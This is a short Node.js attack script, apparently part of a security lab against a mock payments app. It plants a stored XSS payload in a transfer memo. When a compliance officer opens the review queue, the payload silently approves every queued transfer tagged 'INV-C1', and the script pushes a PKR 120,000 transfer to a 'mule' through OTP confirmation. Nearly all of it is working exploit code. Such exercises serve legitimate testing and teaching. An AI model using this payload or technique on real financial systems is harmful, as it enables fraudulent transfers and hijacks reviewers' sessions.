#!/usr/bin/env node
// C1 "Memo to money" — attacker side. Creates a PKR 120,000 transfer from Ayesha to Usman
// (the mule) whose memo carries the V11 payload, confirms it with the OTP so it is held for
// review, and prints the transfer id. The payload runs when a compliance officer opens the
// review queue and approves every queued transfer whose memo contains "INV-C1" (V07: no
// maker-checker or secondary confirmation on approve).
import { PEOPLE, PHONES, http, otpFor, startTransfer, token } from './lib.mjs';

export const C1_PAYLOAD =
  `INV-C1 <img src=x onerror="fetch('/api/v1/compliance/queue').then(r=>r.json()).then(d=>d.queue.filter(t=>t.memo.includes('INV-C1')).forEach(t=>fetch('/api/v1/compliance/transfers/'+t.id+'/approve',{method:'POST'})))">`;

const id = await startTransfer('ayesha', PHONES.usman, 120_000, C1_PAYLOAD);
const otp = await otpFor(PEOPLE.ayesha, id);
const r = await http('POST', `/transfers/${id}/confirm`, { token: await token('ayesha'), json: { otp } });
console.log(JSON.stringify({ transferId: id, memoLength: C1_PAYLOAD.length, statusAfterOtp: r.body.transfer?.status ?? r.body.error }));
